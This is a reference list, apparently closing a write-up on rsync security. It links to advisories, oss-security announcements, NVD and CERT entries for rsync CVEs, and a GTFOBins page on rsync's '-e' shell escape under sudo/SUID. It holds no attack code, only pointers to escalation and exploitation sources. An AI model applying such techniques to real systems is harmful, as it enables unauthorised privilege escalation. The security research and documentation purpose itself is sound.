- Arch Linux advisory ASA-202501-1 / AVG-2858 (3.4.0 CVE set) — https://security.archlinux.org/AVG-2858
- Openwall oss-security, rsync 3.4.0 announcement (2025-01-14) — https://openwall.com/lists/oss-security/2025/01/14/3
- Openwall oss-security, rsync 3.5.0 announcement (2026-08-13) — https://openwall.com/lists/oss-security/2026/08/13/1
- LWN coverage of the 3.5.0 audit/fuzzing pass — https://lwn.net/Articles/1088759
- NVD, CVE-2024-12084 (heap overflow, CVSS 9.8) — https://nvd.nist.gov/vuln/detail/CVE-2024-12084
- CERT/CC VU#952657 (rsync 3.4.0 vulnerabilities) — https://kb.cert.org/vuls/id/952657
- CVE-2014-9512 (legacy symlink write, fixed 3.1.2) — https://nvd.nist.gov/vuln/detail/CVE-2014-9512; Gentoo GLSA 201605-04 — https://security.gentoo.org/glsa/201605-04
- GTFOBins, rsync (`-e` shell escape, sudo/SUID) — https://gtfobins.github.io/gtfobins/rsync/

Prior-pass source (rewritten, not re-linked here): HackTricks 873-pentesting-rsync, CC BY-NC 4.0, accessed 2026-11-13 — every CVE/release claim from it was re-verified against the primary sources above.
